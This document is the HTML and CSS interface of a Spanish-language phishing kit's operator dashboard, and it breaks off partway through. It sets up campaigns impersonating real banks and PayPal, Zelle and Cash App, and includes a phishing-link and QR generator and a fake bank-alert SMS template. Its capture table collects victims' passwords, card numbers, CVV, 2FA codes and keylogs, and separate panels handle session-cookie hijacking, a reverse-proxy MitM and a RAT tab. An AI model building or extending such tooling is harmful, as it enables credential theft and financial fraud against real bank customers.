  .relay-split { display: grid; grid-template-columns: 1fr 1fr; }
  .relay-visual { padding: 12px 14px; display: flex; flex-direction: column; gap: 6px; min-height: 120px; border-right: 1px solid #1a1f2e; }
  .relay-console { padding: 10px 12px; background: #070b12; font-family: monospace; font-size: 10px; max-height: 200px; overflow-y: auto; display: flex; flex-direction: column; gap: 3px; }
  .console-line { color: #ccc; line-height: 1.4; word-break: break-all; }
  .console-line.muted { color: #444; }
  .console-line.req { color: #3498db; }
  .console-line.resp { color: #00ff88; }
  .console-line.token { color: #f39c12; font-weight: 700; font-size: 12px; }
  .console-line.error { color: #e74c3c; }
  .console-line.done { color: #00ff88; font-weight: 600; }
  @media (max-width: 768px) { .relay-split { grid-template-columns: 1fr; } }
  .relay-step { display: flex; align-items: center; gap: 10px; font-size: 12px; color: #aaa; padding: 4px 0; transition: all 0.3s; }
  .relay-step.active { color: #e0e0e0; }
  .relay-step.done { color: #00ff88; }
  .relay-step.done .relay-icon { filter: none; }
  .relay-step .relay-icon { font-size: 14px; width: 20px; text-align: center; }
  .relay-step .relay-text { flex: 1; }
  .relay-step .relay-token { color: #f39c12; font-weight: 700; font-size: 14px; font-family: monospace; padding: 2px 8px; background: #f39c1211; border-radius: 4px; }
  .relay-footer { padding: 8px 14px; background: #0a0e17; font-size: 11px; color: #555; display: flex; justify-content: space-between; }
  .relay-target { color: #3498db; }
  .sms-preview { margin-top: 20px; background: #0d1520; border-radius: 8px; border: 1px solid #00ff8844; overflow: hidden; animation: smsGlow 2s infinite; }
  @keyframes smsGlow { 0%, 100% { border-color: #00ff8844; } 50% { border-color: #00ff88aa; } }
  .sms-preview-header { padding: 10px 14px; background: #0e1a12; font-size: 12px; color: #00ff88; text-transform: uppercase; letter-spacing: 0.5px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid #00ff8822; }
  .sms-preview-body { padding: 14px; display: flex; justify-content: center; }
  .sms-phone { width: 280px; background: #111624; border: 1px solid #2a2f3e; border-radius: 12px; overflow: hidden; }
  .sms-phone-top { display: flex; justify-content: space-between; align-items: center; padding: 8px 12px; background: #0a0e17; font-size: 11px; color: #555; }
  .sms-phone-top .sms-campaign { color: #00ff88; font-weight: 600; }
  .sms-phone-screen { padding: 12px; background: #161b28; }
  .sms-phone-header { display: flex; align-items: center; gap: 8px; margin-bottom: 10px; font-size: 12px; font-weight: 600; color: #e74c3c; }
  .sms-phone-content p { font-size: 12px; line-height: 1.5; color: #ccc; margin-bottom: 10px; }
  .sms-link-placeholder { display: inline-block; padding: 6px 14px; background: #00ff8811; border: 1px solid #00ff8844; border-radius: 6px; font-size: 11px; color: #00ff88; cursor: pointer; margin-bottom: 8px; }
  .sms-footer-placeholder { font-size: 10px; color: #555; line-height: 1.4; }
  .sms-phone-bottom { display: flex; justify-content: space-between; padding: 6px 12px; background: #0a0e17; font-size: 10px; color: #444; }
  .link-gen { margin-top: 16px; background: #0d1520; border-radius: 8px; border: 1px solid #00ff8833; overflow: hidden; }
  .link-gen-header { padding: 10px 14px; background: #111624; font-size: 12px; color: #00ff88; text-transform: uppercase; letter-spacing: 0.5px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid #00ff8822; }
  .link-gen-body { padding: 14px; }
  .link-gen-row { display: grid; grid-template-columns: 1fr 1fr 1fr; gap: 10px; margin-bottom: 12px; }
  .link-gen-field label { display: block; font-size: 10px; color: #555; text-transform: uppercase; letter-spacing: 0.3px; margin-bottom: 4px; }
  .link-gen-preview { background: #0a0e17; border: 1px solid #1a1f2e; border-radius: 6px; padding: 10px; }
  .link-gen-preview-label { font-size: 10px; color: #555; text-transform: uppercase; letter-spacing: 0.3px; margin-bottom: 6px; }
  .link-gen-url { font-size: 13px; color: #3498db; font-family: monospace; word-break: break-all; margin-bottom: 8px; padding: 6px; background: #00000033; border-radius: 4px; user-select: all; }
  .link-gen-actions { display: flex; gap: 8px; }
  .link-gen-actions .btn { font-size: 10px; padding: 4px 12px; }
  .link-gen-qr { padding: 10px 0; }
  .link-gen-qr img { border-radius: 6px; }
  .victims-bar { margin-top: 16px; background: #0d1520; border-radius: 8px; border: 1px solid #1a1f2e; overflow: hidden; }
  .victims-bar-header { padding: 10px 14px; background: #111624; font-size: 12px; color: #3498db; text-transform: uppercase; letter-spacing: 0.5px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid #1a1f2e; }
  .victims-bar-body { padding: 10px 14px; max-height: 200px; overflow-y: auto; }
  .victim-row { display: flex; align-items: center; gap: 10px; padding: 6px 0; border-bottom: 1px solid #111624; font-size: 11px; }
  .victim-row:last-child { border-bottom: none; }
  .victim-row .vr-id { color: #555; font-family: monospace; min-width: 30px; }
  .victim-row .vr-camp { padding: 1px 6px; border-radius: 3px; font-size: 9px; font-weight: 600; min-width: 50px; text-align: center; }
  .victim-row .vr-variant { color: #f39c12; font-size: 10px; }
  .victim-row .vr-status { font-size: 10px; }
  .victim-row .vr-token { font-family: monospace; font-size: 10px; color: #555; flex: 1; }
  .click-bar { margin-top: 16px; background: #0d1520; border-radius: 8px; border: 1px solid #1a1f2e; overflow: hidden; }
  .click-bar-header { padding: 10px 14px; background: #111624; font-size: 12px; color: #3498db; text-transform: uppercase; letter-spacing: 0.5px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid #1a1f2e; }
  .click-bar-body { padding: 10px 14px; max-height: 180px; overflow-y: auto; }
  .click-row { display: flex; align-items: center; gap: 10px; padding: 5px 0; border-bottom: 1px solid #111624; font-size: 11px; animation: slideIn 0.3s ease; }
  .click-row:last-child { border-bottom: none; }
  .click-row .cr-time { color: #555; min-width: 70px; font-family: monospace; font-size: 10px; }
  .click-row .cr-icon { font-size: 12px; }
  .click-row .cr-camp { font-size: 10px; padding: 1px 6px; border-radius: 3px; }
  .click-row .cr-status { font-size: 10px; color: #00ff88; }
  .click-row .cr-vtoken { color: #555; font-family: monospace; font-size: 9px; }
  .tabs { display: flex; gap: 4px; margin-bottom: 16px; }
  .tab { padding: 8px 16px; border: 1px solid #1a1f2e; border-radius: 6px; background: transparent; color: #555; font-size: 12px; cursor: pointer; transition: all 0.2s; }
  .tab.active { background: #111624; color: #00ff88; border-color: #00ff8833; }
  .tab:hover { background: #111624; color: #ccc; }
  .victim-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(260px, 1fr)); gap: 10px; margin-bottom: 20px; }
  .victim-card { background: #111624; border: 1px solid #1a1f2e; border-radius: 8px; overflow: hidden; cursor: pointer; transition: all 0.2s; }
  .victim-card:hover { border-color: #00ff8833; transform: translateY(-1px); }
  .victim-card-top { padding: 10px 12px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid #1a1f2e; }
  .victim-card .v-status { display: flex; align-items: center; gap: 6px; font-size: 10px; }
  .victim-card .v-status .dot { width: 8px; height: 8px; border-radius: 50%; display: inline-block; }
  .victim-card .v-status .dot.live { background: #00ff88; animation: pulse 1s infinite; }
  .victim-card .v-status .dot.done { background: #3498db; }
  .victim-card .v-campaign { font-size: 10px; padding: 2px 8px; border-radius: 4px; font-weight: 600; }
  .victim-card-body { padding: 10px 12px; }
  .victim-card-body .v-user { font-size: 13px; font-weight: 600; color: #e0e0e0; font-family: monospace; margin-bottom: 6px; }
  .victim-card-body .v-detail { font-size: 11px; color: #666; display: flex; align-items: center; gap: 6px; margin: 2px 0; }
  .victim-card-body .v-detail .v-label { color: #555; min-width: 50px; }
  .victim-card-footer { padding: 8px 12px; background: #0a0e17; font-size: 10px; color: #444; display: flex; justify-content: space-between; }
  .modal-field { margin-bottom: 10px; }
  .modal-field .mf-label { font-size: 10px; color: #555; text-transform: uppercase; letter-spacing: 0.3px; margin-bottom: 2px; }
  .modal-field .mf-value { font-size: 13px; color: #e0e0e0; font-family: monospace; word-break: break-all; }
  .wh-field { margin-bottom: 8px; }
  .wh-field label { display: block; font-size: 10px; color: #555; text-transform: uppercase; letter-spacing: 0.3px; margin-bottom: 2px; }
  .wh-field input { width: 100%; padding: 6px 10px; border: 1px solid #333; border-radius: 4px; background: #0a0e17; color: #e0e0e0; font-size: 12px; outline: none; }
  .wh-field input:focus { border-color: #00ff8844; }
  @media (max-width: 768px) { .link-gen-row { grid-template-columns: 1fr; } }
  .leaflet-container { background: #0a0e17 !important; }
  .leaflet-popup-content-wrapper { background: #111624 !important; color: #e0e0e0 !important; border-radius: 6px !important; font-size: 12px !important; }
  .leaflet-popup-tip { background: #111624 !important; }
  .leaflet-popup-content { margin: 8px 12px !important; }
  .leaflet-control-zoom a { background: #111624 !important; color: #e0e0e0 !important; border-color: #1a1f2e !important; }
  .leaflet-control-attribution { display: none !important; }
  @media (max-width: 600px) { .stats-row { grid-template-columns: repeat(2, 1fr); } }
  @media (max-width: 768px) { .stats-row { grid-template-columns: repeat(3, 1fr); } }
  @media (max-width: 600px) {
    .header { flex-direction: column; align-items: start; gap: 12px; }
    .table td, .table th { padding: 8px; font-size: 11px; }
  }
</style>
</head>
<body>
  <!-- LOGIN OVERLAY -->
  <div id="loginOverlay" style="position:fixed;top:0;left:0;width:100%;height:100%;background:#0a0e17;z-index:9999;display:flex;align-items:center;justify-content:center;">
    <div style="background:#111624;border:1px solid #1a1f2e;border-radius:12px;padding:30px;width:340px;text-align:center;">
      <div style="font-size:32px;margin-bottom:10px;">🎯</div>
      <h2 style="font-size:16px;color:#00ff88;margin-bottom:4px;">Panel de Control</h2>
      <p style="font-size:12px;color:#555;margin-bottom:20px;">Inicia sesión para acceder al dashboard</p>
      <div style="margin-bottom:14px;text-align:left;">
        <label style="font-size:11px;color:#888;display:block;margin-bottom:4px;">Usuario</label>
        <select id="loginUser" style="width:100%;padding:8px 10px;border:1px solid #333;border-radius:6px;background:#0a0e17;color:#e0e0e0;font-size:13px;cursor:pointer;outline:none;">
          <option value="admin">🛡️ Admin</option>
          <option value="agente1">🔴 Agente Alpha</option>
          <option value="agente2">🔵 Agente Beta</option>
          <option value="agente3">🟢 Agente Gamma</option>
          <option value="agente4">🟡 Agente Delta</option>
        </select>
      </div>
      <div style="margin-bottom:20px;text-align:left;">
        <label style="font-size:11px;color:#888;display:block;margin-bottom:4px;">Contraseña</label>
        <input type="password" id="loginPass" placeholder="••••••" onkeydown="if(event.key==='Enter')document.getElementById('loginBtn').click()" style="width:100%;padding:8px 10px;border:1px solid #333;border-radius:6px;background:#0a0e17;color:#e0e0e0;font-size:13px;outline:none;">
      </div>
      <button id="loginBtn" style="width:100%;padding:10px;background:#00ff88;color:#0a0e17;border:none;border-radius:6px;font-size:13px;font-weight:600;cursor:pointer;">🔐 Ingresar</button>
      <div id="loginError" style="color:#e74c3c;font-size:11px;margin-top:10px;display:none;"></div>
    </div>
  </div>
    <div class="header">
      <h1>
        🎯 Panel de Control
        <small>Dashboard</small>
        <span class="enc-badge">🔒 AES-256-GCM</span>
      </h1>
      <div class="stats">
        <span id="userBadge" style="display:none;font-size:11px;padding:4px 10px;background:#111624;border:1px solid #333;border-radius:4px;"></span>
        <span id="campCount">📢 <strong id="campName">Banco Nacional</strong></span>
        <span>Capturas: <strong id="count">0</strong></span>
        <button class="btn" onclick="exportCSV()" style="color:#3498db;border-color:#3498db33;font-size:11px;">📥 CSV</button>
        <button class="btn" onclick="exportJSON()" style="color:#f39c12;border-color:#f39c1233;font-size:11px;">📥 JSON</button>
        <button class="btn" onclick="clearAll()">🗑 Limpiar</button>
      </div>
    </div>

    <div style="margin-bottom:16px;padding:10px 14px;background:#111624;border-radius:8px;display:flex;align-items:center;gap:12px;flex-wrap:wrap;" id="blockConfigBar">
      <span style="font-size:12px;color:#888;">🚫 Bloqueo por país:</span>
      <label style="display:flex;align-items:center;gap:6px;font-size:12px;cursor:pointer;">
        <input type="checkbox" id="blockToggle" onchange="toggleBlock()" style="accent-color:#e74c3c;">
        <span id="blockStatus" style="color:#555;">Desactivado</span>
      </label>
      <span style="font-size:11px;color:#555;">Países:</span>
      <div id="blockCountries" style="display:flex;gap:4px;flex-wrap:wrap;font-size:11px;"></div>
      <button class="btn" onclick="editBlockCountries()" style="color:#e74c3c;border-color:#e74c3c33;font-size:10px;padding:4px 10px;">✏️ Editar</button>
      <span id="blockCount" style="font-size:11px;color:#e74c3c;"></span>
    </div>

    <div style="margin-bottom:16px;padding:10px 14px;background:#111624;border-radius:8px;display:flex;align-items:center;gap:12px;flex-wrap:wrap;">
      <span style="font-size:12px;color:#888;">🌐 Rotación de dominios:</span>
      <select id="domainSelect" multiple style="display:none;"></select>
      <input type="text" id="domainInput" placeholder="https://tudominio.com" style="padding:6px 10px;border:1px solid #333;border-radius:4px;background:#0a0e17;color:#e0e0e0;font-size:11px;outline:none;width:220px;">
      <button class="btn" onclick="addDomain()" style="color:#00ff88;border-color:#00ff8833;font-size:10px;padding:4px 10px;">➕ Agregar</button>
      <button class="btn" onclick="loadDomains()" style="color:#3498db;border-color:#3498db33;font-size:10px;padding:4px 10px;">🔄 Recargar</button>
      <span id="domainStatus" style="font-size:10px;color:#555;"></span>
    </div>

    <div style="margin-bottom:16px;padding:10px 14px;background:#111624;border-radius:8px;display:flex;align-items:center;gap:12px;flex-wrap:wrap;">
      <span style="font-size:12px;color:#888;">🔔 Webhooks:</span>
      <label style="display:flex;align-items:center;gap:4px;font-size:11px;cursor:pointer;">
        <input type="checkbox" id="whTelegram" onchange="saveWebhooks()" style="accent-color:#0088cc;"> Telegram
      </label>
      <label style="display:flex;align-items:center;gap:4px;font-size:11px;cursor:pointer;">
        <input type="checkbox" id="whDiscord" onchange="saveWebhooks()" style="accent-color:#5865F2;"> Discord
      </label>
      <button class="btn" onclick="openWebhookConfig()" style="color:#3498db;border-color:#3498db33;font-size:10px;padding:4px 10px;">⚙️ Configurar</button>
      <button class="btn" onclick="testWebhooks()" style="color:#00ff88;border-color:#00ff8833;font-size:10px;padding:4px 10px;">📨 Test</button>
    </div>

    <div style="margin-bottom:16px;padding:10px 14px;background:#111624;border-radius:8px;display:flex;align-items:center;gap:12px;flex-wrap:wrap;">
      <span style="font-size:12px;color:#888;">🔄 Auto Re-Phishing:</span>
      <label style="display:flex;align-items:center;gap:4px;font-size:11px;cursor:pointer;">
        <input type="checkbox" id="rephishToggle" onchange="saveRephishConfig()" style="accent-color:#f39c12;"> Activo
      </label>
      <span style="font-size:11px;color:#555;">Cada</span>
      <select id="rephishDelay" onchange="saveRephishConfig()" style="padding:4px 8px;border:1px solid #333;border-radius:4px;background:#0a0e17;color:#e0e0e0;font-size:11px;cursor:pointer;outline:none;">
        <option value="5">5 min</option>
        <option value="15">15 min</option>
        <option value="30" selected>30 min</option>
        <option value="60">1 hora</option>
        <option value="120">2 horas</option>
        <option value="360">6 horas</option>
        <option value="1440">24 horas</option>
      </select>
      <span id="rephishStatus" style="font-size:10px;color:#555;"></span>
    </div>

    <!-- VICTIMS LIST -->
    <div class="victims-bar" id="victimsBar" style="display:none;">
      <div class="victims-bar-header">
        <span>👥 Víctimas dinámicas generadas</span>
        <span id="victimsBarCount" style="font-size:11px;color:#555;"></span>
      </div>
      <div class="victims-bar-body" id="victimsBarBody">
        <div style="text-align:center;padding:20px;color:#333;font-size:12px;">Genera un enlace para ver las víctimas aquí</div>
      </div>
    </div>

    <!-- CLICK TRACKING -->
    <div class="click-bar" id="clickBar" style="display:none;">
      <div class="click-bar-header">
        <span>🖱️ Clics registrados</span>
        <span id="clickBarCount" style="font-size:11px;color:#555;"></span>
      </div>
      <div class="click-bar-body" id="clickBarBody">
        <div style="text-align:center;padding:20px;color:#333;font-size:12px;">Esperando clics...</div>
      </div>
    </div>

    <!-- WEBHOOK CONFIG MODAL -->
    <div id="whModal" style="display:none;position:fixed;top:0;left:0;width:100%;height:100%;background:#000000aa;z-index:9998;align-items:center;justify-content:center;" onclick="if(event.target===this)closeWhModal()">
      <div style="background:#111624;border:1px solid #1a1f2e;border-radius:12px;width:90%;max-width:500px;max-height:80vh;overflow-y:auto;margin:40px auto;">
        <div style="padding:14px;border-bottom:1px solid #1a1f2e;display:flex;justify-content:space-between;align-items:center;">
          <span style="font-size:13px;color:#00ff88;font-weight:600;">⚙️ Configurar Webhooks</span>
          <button onclick="closeWhModal()" style="background:none;border:none;color:#555;font-size:18px;cursor:pointer;">✕</button>
        </div>
        <div style="padding:14px;">
          <div style="margin-bottom:16px;">
            <div style="font-size:12px;color:#0088cc;font-weight:600;margin-bottom:8px;">📱 Telegram</div>
            <div class="wh-field"><label>Bot Token</label><input type="text" id="whTgToken" placeholder="123456:ABCdef..." style="font-family:monospace;font-size:11px;"></div>
            <div class="wh-field"><label>Chat ID</label><input type="text" id="whTgChat" placeholder="-1001234567890" style="font-family:monospace;font-size:11px;"></div>
          </div>
          <div style="margin-bottom:16px;">
            <div style="font-size:12px;color:#5865F2;font-weight:600;margin-bottom:8px;">💬 Discord</div>
            <div class="wh-field"><label>Webhook URL</label><input type="text" id="whDcUrl" placeholder="https://discord.com/api/webhooks/..." style="font-family:monospace;font-size:11px;"></div>
          </div>
          <div style="margin-bottom:16px;">
            <div style="font-size:12px;color:#ea4335;font-weight:600;margin-bottom:8px;">📧 Email (SMTP)</div>
            <div class="wh-field"><label>SMTP Host</label><input type="text" id="whSmtpHost" placeholder="smtp.gmail.com"></div>
            <div class="wh-field"><label>Puerto</label><input type="number" id="whSmtpPort" value="587" style="width:80px;"></div>
            <div class="wh-field"><label>Usuario</label><input type="text" id="whSmtpUser" placeholder="tu@email.com"></div>
            <div class="wh-field"><label>Contraseña</label><input type="password" id="whSmtpPass" placeholder="••••••"></div>
            <div class="wh-field"><label>From</label><input type="text" id="whSmtpFrom" placeholder="tu@email.com"></div>
            <div class="wh-field"><label>To</label><input type="text" id="whSmtpTo" placeholder="destino@email.com"></div>
          </div>
          <div style="margin-bottom:16px;">
            <div style="font-size:12px;color:#f39c12;font-weight:600;margin-bottom:8px;">📱 SMS (Twilio)</div>
            <div class="wh-field"><label>Account SID</label><input type="text" id="whSmsSid" placeholder="ACxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx" style="font-family:monospace;font-size:11px;"></div>
            <div class="wh-field"><label>Auth Token</label><input type="password" id="whSmsToken" placeholder="••••••••••••••••"></div>
            <div class="wh-field"><label>Número Origen</label><input type="text" id="whSmsFrom" placeholder="+1234567890"></div>
          </div>
          <button onclick="saveWebhooks()" style="width:100%;padding:10px;background:#00ff88;color:#0a0e17;border:none;border-radius:6px;font-size:13px;font-weight:600;cursor:pointer;">💾 Guardar configuración</button>
        </div>
      </div>
    </div>

    <div style="margin-bottom:16px;padding:10px 14px;background:#111624;border-radius:8px;display:flex;align-items:center;gap:12px;flex-wrap:wrap;">
      <span style="font-size:12px;color:#888;">📢 Campaña activa:</span>
      <select id="campSelector" onchange="switchCampaign(this.value)"
        style="padding:6px 10px;border:1px solid #333;border-radius:4px;background:#0a0e17;color:#e0e0e0;font-size:12px;cursor:pointer;outline:none;">
        <option value="nacional">🏦 Banco Nacional</option>
        <option value="santander">🏦 Santander</option>
        <option value="bbva">🏦 BBVA</option>
        <option value="chile">🏦 Banco de Chile</option>
        <option value="estado">🏦 BancoEstado</option>
        <option value="bci">🏦 BCI</option>
        <option value="scotiabank">🏦 Scotiabank</option>
        <option value="itau">🏦 Itaú</option>
        <option value="paypal">💳 PayPal</option>
        <option value="zelle">💳 Zelle</option>
        <option value="cash">💳 Cash App</option>
      </select>
      <button class="btn" onclick="generateLink()" style="color:#00ff88;border-color:#00ff8833;font-size:11px;">🔗 Generar enlace</button>
      <span id="campLink" style="font-size:11px;color:#555;"></span>
    </div>

    <div class="link-gen" id="linkGen" style="display:none;">
      <div class="link-gen-header">
        <span>🔗 Generador de enlaces de phishing</span>
        <button class="btn" onclick="document.getElementById('linkGen').style.display='none'" style="font-size:10px;padding:2px 8px;color:#555;border-color:#333;">✕</button>
      </div>
      <div class="link-gen-body">
        <div class="link-gen-row">
          <div class="link-gen-field">
            <label>Campaña</label>
            <select id="genCampaign" onchange="updateGenPreview()" style="padding:6px 10px;border:1px solid #333;border-radius:4px;background:#0a0e17;color:#e0e0e0;font-size:12px;cursor:pointer;outline:none;width:100%;">
              <option value="auto">🌍 Auto-detectar (por IP)</option>
              <option value="nacional">🏦 Banco Nacional</option>
              <option value="santander">🏦 Santander</option>
              <option value="bbva">🏦 BBVA</option>
              <option value="chile">🏦 Banco de Chile</option>
              <option value="estado">🏦 BancoEstado</option>
              <option value="bci">🏦 BCI</option>
              <option value="scotiabank">🏦 Scotiabank</option>
              <option value="itau">🏦 Itaú</option>
              <option value="paypal">💳 PayPal</option>
              <option value="zelle">💳 Zelle</option>
              <option value="cash">💳 Cash App</option>
            </select>
          </div>
          <div class="link-gen-field">
            <label>Alias (opcional)</label>
            <input type="text" id="genAlias" placeholder="ej: verificar-cuenta" oninput="updateGenPreview()" style="padding:6px 10px;border:1px solid #333;border-radius:4px;background:#0a0e17;color:#e0e0e0;font-size:12px;outline:none;width:100%;">
          </div>
          <div class="link-gen-field">
            <label>Idioma</label>
            <select id="genLang" onchange="updateGenPreview()" style="padding:6px 10px;border:1px solid #333;border-radius:4px;background:#0a0e17;color:#e0e0e0;font-size:12px;cursor:pointer;outline:none;width:100%;">
              <option value="">Auto-detectar</option>
              <option value="es">Español</option>
              <option value="en">English</option>
              <option value="pt">Português</option>
              <option value="fr">Français</option>
            </select>
          </div>
        </div>
        <div class="link-gen-preview">
          <div class="link-gen-preview-label">🔗 Enlace generado:</div>
          <div class="link-gen-url" id="genUrl">—</div>
          <div class="link-gen-actions">
            <button class="btn" onclick="copyGenLink()" style="color:#3498db;border-color:#3498db33;font-size:11px;">📋 Copiar</button>
            <button class="btn" onclick="openGenLink()" style="color:#00ff88;border-color:#00ff8833;font-size:11px;">🌐 Abrir</button>
            <button class="btn" onclick="genQR()" style="color:#9b59b6;border-color:#9b59b633;font-size:11px;">📱 QR</button>
          </div>
        </div>
        <div class="link-gen-qr" id="genQR" style="display:none;text-align:center;padding:10px 0;">
          <div id="genQRCode"></div>
          <div style="font-size:10px;color:#555;margin-top:4px;">Escanea para abrir el enlace</div>
        </div>
      </div>
    </div>

    <div class="stats-row" id="statsRow">
      <div class="stat-card">
        <span class="stat-icon">📊</span>
        <div class="stat-body">
          <span class="stat-val" id="statTotal">0</span>
          <span class="stat-lbl">Total capturas</span>
        </div>
      </div>
      <div class="stat-card">
        <span class="stat-icon">📅</span>
        <div class="stat-body">
          <span class="stat-val" id="statHoy">0</span>
          <span class="stat-lbl">Capturas hoy</span>
        </div>
      </div>
      <div class="stat-card">
        <span class="stat-icon">🏆</span>
        <div class="stat-body">
          <span class="stat-val" id="statTopCamp">—</span>
          <span class="stat-lbl">Campaña + exitosa</span>
        </div>
      </div>
      <div class="stat-card">
        <span class="stat-icon">🖥️</span>
        <div class="stat-body">
          <span class="stat-val" id="statPlataformas">—</span>
          <span class="stat-lbl">Plataforma principal</span>
        </div>
      </div>
      <div class="stat-card">
        <span class="stat-icon">🌍</span>
        <div class="stat-body">
          <span class="stat-val" id="statPaises">—</span>
          <span class="stat-lbl">País principal</span>
        </div>
      </div>
    </div>

    <div class="sms-preview" id="tunnelPanel">
      <div class="sms-preview-header" style="border-color:#3498db44;background:#0e162a;">
        <span>🌐 Túnel Cloudflare</span>
        <span id="tunnelStatus" class="relay-badge waiting">Detenido</span>
      </div>
      <div class="sms-preview-body" style="display:flex;flex-direction:column;gap:10px;">
        <div style="display:flex;gap:8px;align-items:center;">
          <button class="btn btn-primary" id="tunnelStartBtn" onclick="tunnelStart()" style="font-size:11px;padding:6px 14px;background:#3498db;color:#fff;border:none;border-radius:4px;cursor:pointer;">▶ Iniciar túnel</button>
          <button class="btn" id="tunnelStopBtn" onclick="tunnelStop()" style="font-size:11px;padding:6px 14px;border:1px solid #e74c3c;color:#e74c3c;background:transparent;border-radius:4px;cursor:pointer;display:none;">■ Detener</button>
        </div>
        <div id="tunnelUrlBox" style="display:none;">
          <div class="link-gen-preview-label">URL del túnel:</div>
          <div class="link-gen-url" id="tunnelUrl" style="font-size:14px;color:#00ff88;">—</div>
        </div>
        <div id="tunnelError" style="font-size:11px;color:#e74c3c;display:none;"></div>
        <div style="font-size:10px;color:#555;">El túnel expone tu servidor local a Internet vía Cloudflare. El enlace caduca cuando se detiene el proceso.</div>
      </div>
    </div>

    <div class="sms-preview" id="smsPreview" style="display:none;">
      <div class="sms-preview-header">
        <span>📨 SMS en vivo — Víctima viendo el mensaje ahora</span>
        <span class="live" id="smsLiveBadge">EN VIVO</span>
      </div>
      <div class="sms-preview-body">
        <div class="sms-phone">
          <div class="sms-phone-top">
            <span class="sms-campaign" id="smsCampaign">Banco Nacional</span>
            <span class="sms-time" id="smsTime">—</span>
          </div>
          <div class="sms-phone-screen">
            <div class="sms-phone-header">
              <span>🔒</span>
              <span class="sms-alert-title">⚠️ ALERTA DE SEGURIDAD</span>
            </div>
            <div class="sms-phone-content">
              <p id="smsBody">Se detectó un inicio de sesión desconocido en tu cuenta. Por seguridad, tu acceso ha sido restringido temporalmente.</p>
              <div class="sms-link-placeholder">🔗 Verificar identidad</div>
              <div class="sms-footer-placeholder" id="smsFooter">Banco Nacional — Departamento de Seguridad. Si no reconoces esta actividad, ignora este mensaje.</div>
            </div>
          </div>
          <div class="sms-phone-bottom">
            <span id="smsLang">🌐 Español</span>
            <span id="smsIP"></span>
          </div>
        </div>
      </div>
    </div>

    <div id="map"></div>

    <div class="charts-row">
      <div class="chart-box">
        <div class="chart-title">📊 Capturas por campaña</div>
        <canvas id="chartCampaigns"></canvas>
      </div>
      <div class="chart-box">
        <div class="chart-title">🖥️ Plataformas</div>
        <canvas id="chartPlatforms"></canvas>
      </div>
      <div class="chart-box">
        <div class="chart-title">📅 Capturas por día</div>
        <canvas id="chartTimeline"></canvas>
      </div>
    </div>

    <table class="table">
      <thead>
        <tr>
          <th>#</th>
          <th>Campaña</th>
          <th>RUT</th>
          <th>Email</th>
          <th>Contraseña</th>
          <th>Tarjeta</th>
          <th>CVV</th>
          <th>Madre</th>
          <th>2FA</th>
          <th>Docs</th>
          <th>Keylog</th>
          <th>IP</th>
          <th>País</th>
          <th>Hora</th>
        </tr>
      </thead>
      <tbody id="tbody">
        <tr><td colspan="14"><div class="empty">Esperando víctimas...</div></td></tr>
    </tbody>
  </table>

    <!-- PANEL SESIONES ACTIVAS -->
    <div class="sms-preview" id="sessionsPanel" style="margin-top:16px;">
      <div class="sms-preview-header" style="border-color:#9b59b644;background:#0e162a;">
        <span>🔑 Sesiones activas (cookies de auto-login)</span>
        <span id="sessionsCount" style="font-size:11px;color:#888;">0</span>
      </div>
      <div class="sms-preview-body" id="sessionsBody" style="padding:8px;">
        <div style="text-align:center;padding:16px;color:#555;font-size:12px;">Esperando capturas con auto-login exitoso...</div>
      </div>
    </div>

    <div class="tabs" style="flex-wrap:wrap;">
      <button class="tab active" onclick="switchTab('capturas')">📋 Capturas</button>
      <button class="tab" onclick="switchTab('victimas')">👥 Víctimas <span id="victimCount" style="font-size:10px;color:#555;"></span></button>
      <button class="tab" onclick="switchTab('mitm')">🔄 MitM</button>
      <button class="tab" onclick="switchTab('abtest')">📊 A/B Test</button>
      <button class="tab" onclick="switchTab('templates')">📝 Plantillas</button>
      <button class="tab" onclick="switchTab('usuarios')">👤 Usuarios</button>
      <button class="tab" onclick="switchTab('sistema')">⚙️ Sistema</button>
      <button class="tab" onclick="switchTab('c2')">🤖 RAT</button>
    </div>

    <!-- PANEL MITM -->
    <div id="mitmPanel" style="display:none;">
      <div style="background:#0d1520;border-radius:8px;border:1px solid #3498db44;overflow:hidden;">
        <div style="padding:10px 14px;background:#0e162a;font-size:12px;color:#3498db;text-transform:uppercase;letter-spacing:0.5px;display:flex;justify-content:space-between;align-items:center;border-bottom:1px solid #3498db22;">
          <span>🔄 Reverse Proxy MitM</span>
          <span id="mitmStatus" class="relay-badge waiting">Inactivo</span>
        </div>
        <div style="padding:14px;display:flex;flex-direction:column;gap:10px;">
          <div style="display:flex;gap:8px;flex-wrap:wrap;">
            <select id="mitmBankSelect" style="padding:6px 10px;background:#0a0e17;border:1px solid #333;border-radius:4px;color:#e0e0e0;font-size:12px;">
              <option value="nacional">Banco Nacional</option>
              <option value="santander">Santander</option>
              <option value="bbva">BBVA</option>
              <option value="chile">Banco de Chile</option>
              <option value="estado">BancoEstado</option>
              <option value="bci">BCI</option>
              <option value="scotiabank">Scotiabank</option>
              <option value="itau">Itaú</option>
              <option value="paypal">PayPal</option>
              <option value="zelle">Zelle</option>
              <option value="cash">Cash App</option>
            </select>
            <button onclick="mitmStart()" id="mitmStartBtn" style="padding:6px 14px;background:#3498db;color:#fff;border:none;border-radius:4px;cursor:pointer;font-size:12px;">▶ Iniciar MitM</button>
            <button onclick="mitmStop()" id="mitmStopBtn" style="padding:6px 14px;border:1px solid #e74c3c;color:#e74c3c;background:transparent;border-radius:4px;cursor:pointer;font-size:12px;display:none;">■ Detener MitM</button>
          </div>
          <div id="mitmInfo" style="font-size:11px;color:#888;display:none;">
            <div>🔗 URL de ataque: <span id="mitmUrl" style="color:#3498db;font-family:monospace;"></span></div>
            <div style="margin-top:4px;">🏦 Bancos proxeados: <span id="mitmBankName" style="color:#00ff88;"></span></div>
            <div style="margin-top:8px;font-size:10px;color:#555;">El MitM intercepta todo el tráfico hacia el banco real. Cada form submission, cookie y token es capturado automáticamente.</div>
          </div>
          <div id="mitmCaptured" style="margin-top:4px;">
            <div style="font-size:11px;color:#888;margin-bottom:6px;">📦 Datos capturados por MitM: <span id="mitmCount" style="color:#00ff88;">0</span></div>
            <div id="mitmCapturesList" style="max-height:150px;overflow-y:auto;font-size:10px;font-family:monospace;"></div>
          </div>
        </div>
      </div>
    </div>

    <!-- PANEL A/B TESTING -->
    <div id="abtestPanel" style="display:none;">
